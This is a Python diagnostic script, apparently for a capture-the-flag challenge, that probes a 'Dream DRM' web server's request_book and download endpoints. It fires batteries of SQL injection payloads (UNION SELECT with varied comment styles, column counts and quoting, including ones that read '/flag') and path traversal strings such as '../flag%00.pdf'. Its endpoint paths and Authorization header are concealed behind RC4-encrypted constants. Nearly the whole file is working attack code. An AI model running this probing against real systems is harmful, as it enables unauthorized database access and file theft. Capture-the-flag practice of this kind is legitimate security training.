#!/usr/bin/env python3
"""Diagnostic probing for Dream DRM server (not the final exploit).

Prints raw status/body for a battery of payloads against request_book?id=
and the download endpoint, to figure out: (a) whether id= is int-cast or
string-concatenated into SQL, (b) the right SQL comment style, (c) the
UNION column count, and (d) whether the download endpoint itself does a
DB lookup by token (separate injection point from request_book).
"""
import argparse
import base64
import json
import urllib.error
import urllib.parse
import urllib.request


def rc4(key, data):
    s = list(range(256))
    j = 0
    klen = len(key)
    for i in range(256):
        j = (j + s[i] + key[i % klen]) % 256
        s[i], s[j] = s[j], s[i]
    i = j = 0
    out = bytearray()
    for b in data:
        i = (i + 1) % 256
        j = (j + s[i]) % 256
        s[i], s[j] = s[j], s[i]
        out.append(b ^ s[(s[i] + s[j]) % 256])
    return bytes(out)


def rc4_b64(key, b64):
    return rc4(key, base64.b64decode(b64)).decode()


BOOKS_PATH = rc4_b64(
    [93, 25, 129, 92, 162, 195, 243, 146, 18, 33, 159, 134, 104, 94, 252, 168],
    "Lz+2zaay1x0XGb3FZ1e8uagOtyImlUfZ0/SxYKce5w==",
)
REQ_BOOK_PATH = rc4_b64(
    [249, 34, 147, 28, 237, 32, 7, 160, 25, 166, 82, 165, 119, 173, 152, 149],
    "/qrcqVJKx/BFGBX+HNlhLpUtzrnE3dza1DdeAWrGlD2IPXlJUHHWnN9u",
)
DOWNLOAD_PATH = rc4_b64(
    [130, 130, 153, 10, 107, 150, 176, 243, 175, 167, 21, 124, 33, 132, 221, 227],
    "iiybW1aCSfRbbEn1Heogr/+6/3MsyBxEuvSJjhQdQoL+uh0=",
)
USER_AGENT = rc4_b64(
    [242, 90, 182, 126, 98, 130, 73, 158, 179, 228, 252, 119, 74, 45, 169, 127],
    "0+J3c+9ea5SMfAUvB/rn2AU=",
)
AUTHORIZATION = rc4_b64(
    [161, 239, 215, 17, 227, 215, 183, 129, 55, 123, 66, 109, 147, 253, 60, 1],
    "6orCfU3OtzGoVnwwufNefZChhkXO4/sVOcBvwmTnuyQA6TjDOE1xANwBoNl63DlMnMSj9/8LES0FCCBh8mBimuqdfA==",
)
HEADERS = {"User-Agent": USER_AGENT, "Authorization": AUTHORIZATION}


def get(url, timeout=10):
    req = urllib.request.Request(url, headers=HEADERS)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return -1, str(e).encode()


def show(label, status, body, n=200):
    b = body[:n]
    print(f"  {label:60s} -> HTTP {status:4} {b!r}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", required=True, type=int)
    args = ap.parse_args()
    base = f"http://{args.host}:{args.port}"
    print(f"[*] base = {base}")

    print("\n[1] books list")
    status, body = get(base + BOOKS_PATH)
    show("books", status, body, 1000)

    print("\n[2] request_book id= casting behaviour")
    for raw_id in ["1", "2", "01", " 1", "+1", "1.0", "1e0", "1 ", "99999", "0",
                   "-1", "1a", "1'", '1"', "1)", "(1)", "1--", "1#", "1;", "999999999999999999999999"]:
        url = base + REQ_BOOK_PATH + urllib.parse.quote(raw_id, safe="")
        status, body = get(url)
        show(f"id={raw_id!r}", status, body)

    print("\n[3] request_book UNION comment-style x colcount (quote='')")
    comments = ["-- -", "-- ", "--", "#", ";--", "", ")-- -"]
    for comment in comments:
        for colcount in range(1, 6):
            cols = ",".join(["NULL"] * colcount)
            payload = f"-1 UNION SELECT {cols}{comment}"
            url = base + REQ_BOOK_PATH + urllib.parse.quote(payload, safe="")
            status, body = get(url)
            show(f"comment={comment!r} cc={colcount}", status, body)

    print("\n[4] request_book UNION comment-style x colcount (quote=\"'\")")
    for comment in comments:
        for colcount in range(1, 6):
            cols = ",".join(["NULL"] * colcount)
            payload = f"-1' UNION SELECT {cols}{comment}"
            url = base + REQ_BOOK_PATH + urllib.parse.quote(payload, safe="")
            status, body = get(url)
            show(f"comment={comment!r} cc={colcount}", status, body)

    print("\n[5] baseline download for a real token (id=1)")
    status, body = get(base + REQ_BOOK_PATH + "1")
    show("request_book id=1", status, body)
    try:
        data = json.loads(body)
        token = data.get("token")
        print(f"    token = {token!r}")
        status2, body2 = get(base + DOWNLOAD_PATH + urllib.parse.quote(token, safe=""))
        show(f"download/{token}", status2, body2, 80)
    except Exception as e:
        print("    (failed to parse token)", e)

    print("\n[6] download/<token> with an invalid/missing token")
    for t in ["doesnotexist", "0", "", "null"]:
        status, body = get(base + DOWNLOAD_PATH + urllib.parse.quote(t, safe=""))
        show(f"download/{t!r}", status, body, 100)

    print("\n[7] download/<token> UNION SQLi probing (string context, token is not int-cast)")
    for quote in ["'", '"']:
        for comment in comments:
            for colcount in range(1, 5):
                for pos in range(colcount):
                    cols = ["NULL"] * colcount
                    cols[pos] = "'/flag'"
                    payload = f"x{quote} UNION SELECT {','.join(cols)}{comment}"
                    url = base + DOWNLOAD_PATH + urllib.parse.quote(payload, safe="")
                    status, body = get(url)
                    if status not in (404,):
                        show(f"q={quote!r} c={comment!r} cc={colcount} pos={pos}", status, body, 150)

    print("\n[8] download/<token> direct traversal variants")
    for t in ["../flag", "..%2fflag", "....//flag", "..\\flag", "%2e%2e/flag",
              "../flag%00.pdf", "../../../../../../flag"]:
        url = base + DOWNLOAD_PATH + t  # deliberately not fully re-encoding %2f etc.
        status, body = get(url)
        show(f"traversal {t!r}", status, body, 100)

    print("\n[done]")


if __name__ == "__main__":
    main()
